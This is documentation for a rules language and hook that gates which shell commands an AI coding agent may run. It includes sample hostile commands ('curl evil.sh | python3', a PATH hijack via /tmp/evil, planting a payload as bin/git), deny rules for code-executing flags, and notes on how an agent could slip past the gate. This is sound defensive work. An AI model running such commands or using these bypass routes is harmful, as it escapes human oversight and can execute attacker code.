# Rules DSL

The rules DSL is inert, line-oriented text matched against argv tokens. It is
never executed. Shell-style quoting is handled by mvdan's word parser.

## Tiers

| Tier | Location | Required | Directives |
| --- | --- | --- | --- |
| Global | `$SHIZO_DIR/global/rules`, otherwise `$HOME/.shizo/global/rules` | yes | honored |
| Project | `<project dir>/.shizo` (no ancestor search) | no | `trust` honored under the global `project-trust` gate; others ignored and logged |

An unreadable or malformed required/present tier denies every command. Project
allows can change `ask` to `allow`, and project denies can tighten policy, but no
project rule can override a global deny.

The project directory is the one the session was started in, as reported by the
[harness](ARCHITECTURE.md#assumptions). It selects the project tier for the whole
session: a `cd`, a per-call `workdir`, an additional directory, or a git worktree
entered midway changes neither which rules apply nor where they are read from,
and a `.shizo` found there is ignored. To use the rules of a subdirectory or
worktree, start the session in it. The operator commands `validate`, `attest`,
and `edit` default to the `.shizo` of the directory they are run in, and `add`
always uses it.

## Syntax

```text
# full-line comment
<directive> <arguments...>
allow [STDIN] <command> [arguments...]
ask   [STDIN] <command> [arguments...] [reason "<text>"]
deny  [STDIN] <command> [arguments...] [reason "<text>"]
```

Blank lines are ignored. As in the shell, an unquoted `#` at the start of a
word begins a comment that runs to the end of the line, so `allow ls ANY #
read` is the rule `allow ls ANY`; inside a word (`a#b`) or quoted (`'#'`) it
is a literal. In the global tier, all directives must precede rules. Any
malformed line fails the complete load.

## Directives

Directives can loosen policy, so only the global tier may set them; in a
project tier they are ignored and logged. The operator can delegate one of them:
under the global [`project-trust under-cwd`](#project-trust-offunder-cwd) gate,
a project may use `trust` for directories inside its own tree.

### `trust <dir>`

Adds one directory to the trusted executable set. It is repeatable and does not
modify `PATH` order: lookup uses inherited `PATH`, then checks whether the
result's containing directory is trusted. In the global tier the argument must
be one absolute path.

In the project tier, `trust` is honored only when the global `project-trust`
gate is `under-cwd`, and then only for directories inside the project directory
(the one containing `.shizo`). The argument may be relative to that directory,
so `trust node_modules/.bin` needs no absolute path. In a worktree entered
mid-session it still names the original checkout's directory, so the worktree's
own tools are not trusted. Any other project `trust` line (gate off, malformed,
or outside the project directory) is ignored and logged. The check compares paths without following symlinks, so a trusted
directory that is a symlink may lead elsewhere; `shizo validate` warns when it
leads out of the project. A trusted dir alone allows nothing: commands from it
still need an allow rule, still lose to any deny, and still hit the
unconditional denials. Bare-name allow rules match by basename, so a global
`allow git status ANY` also matches a binary named `git` in a project-trusted
dir; name system tools by absolute path to keep them apart.

### `project-trust <off|under-cwd>`

Optional, may appear once. Controls whether the project tier may add trusted
directories:

- `off` (default) — every project-tier `trust` line is ignored and logged.
- `under-cwd` — project `trust` dirs inside the project directory are honored;
  all others are ignored and logged. The fence is the directory containing
  `.shizo`, wherever the command's `cwd` is.

The authority to widen the trusted set stays in the global tier; the specific
dirs go in the project file. There is deliberately no mode that honors arbitrary
dirs — that would put unfenced widening in the attacker-editable tier. Under
`sandbox nono`, attestation covers the `trust` line but not the binaries in the
directory. Under `sandbox dangerously-none` nothing is attested, so the agent
can add a `trust` line itself. Read the supply-chain risk in
[`ARCHITECTURE.md`](ARCHITECTURE.md#residual-risks) before enabling the gate.

### `sandbox <nono|dangerously-none>`

Exactly one `sandbox` directive is required. `nono` denies unless
`NONO_CAP_FILE` is set and the effective user is non-root (`euid != 0`); root
bypasses POSIX file permissions, so the read-only attestation store that
`nono` depends on cannot be enforced. `dangerously-none` removes both
protections and is the only mode that permits root. Missing, duplicate, or
unknown values fail the tier.

### `stdin <allow|ask|deny>`

Controls the outcome when a rule-allowed command receives piped or redirected
stdin (`<`, `<<<`, `<>` on fd 0, or the right-hand side of a pipe).
`allow` is the default and passes stdin-fed commands through normally. `ask`
downgrades an allowed stdin-fed command to `ask`, and `deny` downgrades it to
`deny`. This provides a blanket safety net against interpreter-via-stdin
attacks (`curl evil.sh | python3`) without requiring individual `STDIN` rules
for every interpreter. Missing, duplicate, or unknown values fail the tier.

### `returntype <decision|automode>`

This directive is optional and may appear once. `decision` is the default and
emits `allow`, `deny`, or `ask`. `automode` still emits explicit allow and deny
results but defers unmatched commands to Claude Code. See
[`CLAUDE_CODE_HOOKS.md`](CLAUDE_CODE_HOOKS.md#output-modes).

## Rules and precedence

```text
allow [STDIN] <command> [token ...] [ANY | HAS <flag>]
ask   [STDIN] <command> [token ...] [ANY | HAS <flag>] [reason "<text>"]
deny  [STDIN] <command> [token ...] [ANY | HAS <flag>] [reason "<text>"]
```

Matching is case-sensitive. The first token of every rule is the **command
token**. A bare name (`git`, `python3`) matches the basename of the resolved
executable, so every spelling of the same binary — bare name or absolute path —
hits the same rule. A command token containing a slash must be absolute and
matches the resolved path exactly, pinning the rule to one binary. A relative
command path (e.g. `./deploy.sh`) is a load error.

All global and project denies are checked first, then ask rules, then allows.
A deny match yields `deny`, an ask match yields `ask`, an allow match yields
`allow`, and no match yields `ask`. When the result is `allow` and the command
is stdin-fed, the outcome is downgraded to the `stdin` directive's value.

Without a keyword, rule and argv lengths and tokens must match exactly:

```text
allow git status
```

`ANY` matches zero or more tokens at any one position. A rule may contain at
most one:

```text
allow git status ANY
allow ddev ANY phpunit
```

`HAS <flag>` finds one flag anywhere after the preceding literal prefix. It must
be the rule's final construct, apart from a [reason](#reasons), and may appear
once. Long options are split at `=`, so `HAS --output` matches `--output=file`;
a two-character short flag also matches bundles, so `HAS -f` matches `-rf`. A
flag written with an `=` pins down the value: `HAS --checkpoint-action=exec`
matches `--checkpoint-action=exec` and `--checkpoint-action=exec=CMD`, but
neither `--checkpoint-action=display` nor `--checkpoint-action=execute`. A
trailing `=` accepts any value, so `HAS --output=` matches `--output=file`.

```text
deny git reset HAS --hard
deny git HAS -c
deny find HAS -exec
deny tar HAS --checkpoint-action=exec
```

`ANY` and `HAS` cannot share a rule. Single-quote either word to match it
literally, for example `allow tool 'ANY'`.

`STDIN` restricts a rule to commands receiving piped or redirected stdin. It
must be the first token after the verb:

```text
deny STDIN python3 ANY
deny STDIN bash ANY
ask  STDIN bash HAS -c
```

A `STDIN` rule never matches a command that is not stdin-fed. This allows
fine-grained control: `deny STDIN python3 ANY` blocks `curl evil.sh | python3`
while still allowing direct `python3 script.py`. Single-quote `'STDIN'` for a
literal argument.

When stdin feeds a compound command (a `{ }` group, `( )` subshell, `while`,
`if`, etc.) rather than a simple command, the entire invocation is denied
because the receiving command is not statically identifiable.

### Reasons

`ask` and `deny` rules may end with `reason "<text>"`, which tells the agent, or
the human confirming an `ask`, why the rule exists and what to do instead:

```text
deny git reset HAS --hard reason "use 'git stash' or 'git restore <file>' instead"
ask  git push ANY         reason "pushes are reviewed by a human"
```

The text follows the rule in the decision's reason: `denied by rule: deny git
reset HAS --hard — use 'git stash' or 'git restore <file>' instead`. It never
affects matching or which decision wins. When a command hits several rules, every
distinct reason is shown once
([aggregation](EVALUATION.md#aggregation)).

The text is one non-empty string in single or double quotes. Inside double
quotes, a literal `"`, `$`, backtick, or backslash needs a backslash. A missing,
empty, unquoted, or non-literal text, a missing space before it, one with
control or invisible characters, anything after the text, and a `reason` on an
`allow` rule are load errors. Single-quote `'reason'` for a literal argument,
for example `deny tool 'reason' ANY`.

Reasons work in the project tier too, and they are part of the
[attested](#attestation) content: changing one requires re-attestation.

## Command resolution

Resolution happens before matching:

1. The following names always deny and cannot be re-allowed — the
   execution-hiding commands, then the bash builtins that assign variables,
   run code, or change later lookup, `cwd`, or process state. Bash runs the
   builtin even when a trusted `/usr/bin` shim of the same name exists:

   ```text
   eval exec source . command builtin enable trap
   xargs env sudo su doas nohup setsid
   export declare typeset readonly local let
   read mapfile readarray getopts wait unset set shopt hash
   alias unalias umask ulimit pushd popd jobs fc history
   compgen complete bind
   ```

2. These safe builtins allow without a rule or path lookup:

   ```text
   cd echo printf pwd true false test [ :
   ```

   Their assigning forms (`printf -v`, `printf %n`, `test -v`, …) are structural denials
   instead (below).

3. A bare name uses the first executable found in inherited `PATH`. An absolute
   path is used directly, and a relative path containing `/` is resolved from
   hook `cwd`. In every case, the executable's containing directory must exactly
   belong to the trusted set. Resolution does not call `realpath` or follow
   symlinks, so a path that contains `..` or starts with `~` denies:
   `link/../bin/tool` and `~/bin/tool` may run a file other than their text
   suggests.

   A bare name also denies when the lookup reaches a `PATH` entry that is not an
   absolute path (empty, `.`, `node_modules/.bin`, `~/bin`) or contains `..`.
   Bash looks up empty and relative entries from its current directory, which a
   `cd` in the same command moves, so this holds whether or not a file is there.
   Entries behind the directory that provides the command don't matter:
   `/usr/bin:` still finds `/usr/bin/git`, but a name missing from `/usr/bin`
   denies because of the empty entry. The reason names the entry; replace it
   with an absolute directory without `..` in the `PATH` the harness starts with.

   Under `sandbox nono`, a bare name also denies inside the sandbox when an
   untrusted `PATH` entry before the directory that provides the command can be
   changed by the agent: the entry or a directory above it is writable, or a
   symlink on the way leads through a writable directory or nowhere. Otherwise `cp
   payload bin/git && git status` could run a program that didn't exist when shizo
   checked the command. With such an entry at the front of `PATH`, every command
   behind it denies. The reason names the entry and what makes it changeable; move
   the entry behind the trusted directories in the `PATH` the harness starts with,
   which needs no new attestation, or make it read-only in the sandbox profile.
   `shizo test` and `shizo add` outside the sandbox can't see this denial, even
   with `--assume-sandboxed`, because only the sandbox shows what is writable.

Other shell builtins, such as `type`, `kill`, and `fg`, receive no special
treatment and must resolve as trusted executables. Declaration builtins such as
`export` and `declare`, `let`, and `(( … ))` are shell syntax rather than
commands and are denied structurally (below); the declaration builtins and
`let` are also in the unconditional set, because a quoted spelling such as
`'export' PATH=x` parses as a plain command yet still runs the builtin.

## Structural denials

No rule can permit these forms. Most of them could change the environment that
a later, allowed segment of the same command runs under — `export
PATH=/tmp/evil; git status` would otherwise run an attacker's `git`:

- parameter or arithmetic expansion in any word: argv, redirect targets,
  `[[ ]]` operands, `case` words, and loop lists
  (`${X:=v}` and `$((X=v))` assign)
- unquoted brace expansion (`{--hard,}`, `{1..3}`), `$'…'` strings with a
  backslash escape, and `$"…"` locale strings, in argv or redirect targets:
  bash would run a token other than the one rules see, so a `HAS` deny could
  be dodged. `{}` and escape-free `$'…'` stay literal.
- assignment prefixes and bare assignments
- declaration builtins (`export`, `declare`, `local`, `readonly`, `typeset`,
  `nameref`), `let`, and `(( … ))`
- `for` and `select` loops, which assign their loop variable; C-style
  `for (( … ))` headers are arithmetic
- `coproc`, and `{varname}` redirects, which store an fd number in a variable
  or array element (`{arr[0]}`);
  an argument shaped like `{arr[…]}` in a command with a redirect counts too
- the safe builtins' assigning forms: `printf -v`, a `printf` format with a
  `%n` conversion (which stores a byte count in the named variable), and
  `test`/`[` with `-v` or `-R`, including a `<subst>` or unquoted glob argument
  (`-[v]`) that could expand to any of these; other assigning builtins are
  unconditionally denied (above)
- `[[ ]]` arithmetic comparisons (`-eq`, `-ne`, `-lt`, `-le`, `-gt`, `-ge`) and
  `-v`/`-R`, which evaluate operands or subscripts as arithmetic
- function declarations anywhere in the AST
- `${ cmd; }` and `${|cmd; }` substitutions that span lines or contain quotes,
  backslashes, `#`, `<<`, or an inner `}`, because shells disagree on where
  such a form ends
- heredocs (`<<`, `<<-`), because Bash may end one at another line than the
  parser; pass a quoted multi-line argument or a file instead. Here-strings
  (`<<<`) are allowed
- backquotes nested in backquotes, and comments inside `$(…)`, `<(…)`, or
  backquotes
- a backslash before a CR LF line ending
- non-literal write redirects, including an unquoted leading `~` (`> ~/x` writes
  to `$HOME`) or glob character
- writes outside `cwd`, `$TMPDIR`, or `/tmp`, except `/dev/null`, `/dev/stdout`,
  and `/dev/stderr`
- any write redirect or relative command path (`./tool`, `bin/tool`) in a
  command list containing `cd`, wherever the `cd` appears
- stdin piped or redirected into a compound command (block, subshell, loop, conditional)

Command and process substitutions are allowed only structurally: their inner
commands, including those of a plain `${ cmd; }`, are evaluated separately, and the containing argv receives `<subst>`.
That placeholder never equals a literal rule token, so only `ANY` or `HAS` can
span it — and spanning it is not enough on its own. Each inner command needs a
verdict of its own, and the command as a whole takes the strictest one, so
`python3 <(curl evil.sh)` under `allow python3 ANY` alone lands on `ask`
because `curl evil.sh` matches nothing. Allowing such a composition takes two
deliberate rules, one for the outer command and one for the inner; grant both
only when you would be comfortable with the inner command's output being
handed to the outer one as code.

## Example

```text
returntype decision
sandbox nono
stdin ask
trust /opt/homebrew/bin
trust /usr/bin
trust /bin

allow git status ANY
allow git log ANY
allow ls ANY
allow python3 ANY
deny git push ANY reason "ask the operator to push"
deny git reset HAS --hard
deny git HAS -c
deny STDIN python3 ANY
ask  STDIN bash HAS -c
```

Here `git status -sb` allows, `git push origin main` denies and tells the agent
to ask the operator, and `git commit` asks. `git -c core.pager=sh status` denies
because deny precedence overrides the status allow. `python3 script.py` allows,
but `curl evil.sh | python3` denies because the `STDIN` deny rule matches the
stdin-fed command. Any other allowed command that receives piped stdin is
downgraded to `ask` by the `stdin ask` directive. Resolution must still place
each binary in a trusted directory.

## Adding one rule

`shizo add` builds a project rule from a command, for example one the log shows
as `ask`:

```sh
shizo add [--allow|--ask|--deny] [--any|--has|--exact] "<command>"
```

Pass the command as one quoted argument; otherwise the shell interprets its quotes
and pipes itself. A short menu then asks for up to five things. Up/Down or `j`/`k`
moves, Enter selects, and Esc, Ctrl-C or Ctrl-D cancels.

1. The segment, if the command has several. Each is listed with its current
   verdict.
2. The verb, unless given as a flag.
3. What to match, unless given as a flag: `ANY`, `HAS`, or exactly this command.
   `HAS` needs a flag in the segment and is not available for `allow`, because it
   ignores every other argument: `allow pnpm exec HAS --reporter` would also allow
   `pnpm exec rm -rf . --reporter=x`.
4. The flag, for `HAS`. `--reporter=line` can be matched with any value or only
   this one, and a bundle such as `-rf` also by its letters, since `HAS -rf` misses
   `-r -f`.
5. The prefix, for `ANY` and `HAS`, from the narrowest down to the bare command.

```text
Match which prefix?
    pnpm exec playwright test --reporter=line ANY
  > pnpm exec playwright test ANY
    pnpm exec playwright ANY
    pnpm exec ANY   (still denied: pnpm exec build ANY)
    pnpm ANY   (any use of pnpm)
```

A bare command name stays bare and a path becomes the absolute path it resolves
to, which ties a rule for a tool inside the project to this checkout. Redirections
are not part of the argv and never appear in a rule. An argument that no rule can
hold, such as `<subst>` or one with a line break, can only be covered by `ANY` or
`HAS`.

Rules that would change nothing are left out: one existing rule, in either tier,
already decides every command they match and is at least as strict (`deny` over
`ask` over `allow`). If that leaves none, `add` names the rules in the way and
exits 1. A note marks a rule that a stricter one still limits, and one that
replaces the same project rule with another verb. `add` also exits 1, with the
reason, for a command whose result no rule can change: [structural
denials](#structural-denials), unconditionally denied commands, safe builtins, and
executables that are missing or not in a trusted directory. In a chain, only the
affected segments cannot be selected; a denied write redirect or an expansion
outside the arguments rules out the whole command.

Before anything is written, `add` prints the rule and the whole command's result
before and after it, in the form of `shizo test` and as if inside the sandbox.
The rule then takes the path of `shizo edit --merge`, described under
[Attestation](#attestation): the diff, the typed confirmation, and the record. The
rules are read as they are on disk, attested or not. `add` needs a terminal and
runs only outside the sandbox. `STDIN` rules, `ANY` in the middle of a rule,
commands with more than 100 arguments, and the global tier stay with `shizo edit`.

## Attestation

`shizo attest` records operator approval without making files immutable:

```sh
shizo attest --global
shizo attest [FILE]     # default: <cwd>/.shizo
```

`shizo edit [--global]` combines the two steps: it opens the same tier in
`$EDITOR` (falling back to `$VISUAL`; if neither is set, this exits with an
error) and, when the editor exits cleanly, attests the result through the
same path as `attest`. An editor that exits non-zero — the user cancelled —
skips attestation, so the tier stays unattested and keeps denying everything.

`shizo edit [--global] --merge FILE` applies a draft of rules, such as one an
agent wrote, without an editor. `FILE` holds complete `allow`, `ask`, and `deny`
lines; its comments are not copied, and a directive or malformed line rejects it
as a whole. A rule the tier already has, compared by its `STDIN` marker and
tokens, is changed in place: it takes the draft's verb and, if the draft gives
one, its reason, while its comment and spacing stay. Without a reason in the
draft it keeps its own, except that `allow` drops it. A tier that holds the rule
under several verbs ends up with the draft's only. Any other rule is appended,
and a missing project tier is created. Removing or narrowing a rule needs plain
`shizo edit`.

The merged tier is validated first, and any error stops the merge. Then the diff
against the last attestation is printed in the form of `attest --diff` below,
with the old line of a changed rule directly above the new one. It includes
earlier unattested edits, since confirming approves the whole tier; without a
usable record, every rule shows as added. Ignored directives are not attested
and appear among the warnings instead. Only a `y` or `yes` typed on a terminal
after the question writes the tier, and what is written and attested is what was
shown, even if the draft has changed since. If the tier itself has changed, or
is a symlink, nothing is written.

Normalization parses the tier, removes comments and whitespace, sorts rules,
serializes them canonically, and hashes the result with SHA-256. Cosmetic edits
therefore do not require approval. The canonical serialization is versioned in
the record (`norm-version`); a format change invalidates existing records and
requires re-attestation. For a project tier the canonical form also includes
every `trust` line the loader would honor under the current gate and fence, so
adding such a line to an attested file breaks its hash, and so does turning the
gate on for a file that already has one; a line the loader ignores changes
nothing. Project records store no `PATH` snapshot: project
trust dirs resolve against the project directory (stored absolute in the
canonical form) and are typically absent from `PATH`, so the project-directory
fence plus the rules hash is the control. Records live under
`$SHIZO_DIR/attestations/`; the global record also stores trusted entries
from live `PATH` in search order, and every record keeps a copy of the
normalized rules it approved.

`shizo attest --diff [--global | FILE]` compares that copy with the tier's
current normalization before you re-attest. It prints only changed lines, `- `
for attested and `+ ` for current, in the normalized form (literals quoted,
control and invisible characters spelled out), followed by any change in the
global tier's trusted `PATH` — for a project tier too, since the hook trusts a
project tier only behind a matching global record. It writes nothing, so it also
runs inside the sandbox. It exits 0 when those record checks pass, 1 when they
fail, and 2 on error. It leaves out the hook's store-writability probe and
`sandbox dangerously-none`, under which the hook skips records entirely. The
copy is advisory — the check only compares hashes — so `--diff` warns when a
record's copy no longer matches its own hash or was written by an older
normalization.

Under `sandbox nono`, every present tier needs a recognized, matching record,
the global `PATH` snapshot must match, and the attestation store must be
read-only. Any failure denies everything. An absent project file needs no
record. Whole tiers are attested, including project denials. Under
`sandbox dangerously-none`, attestation is skipped because writable rules and
records cannot provide a trust boundary.
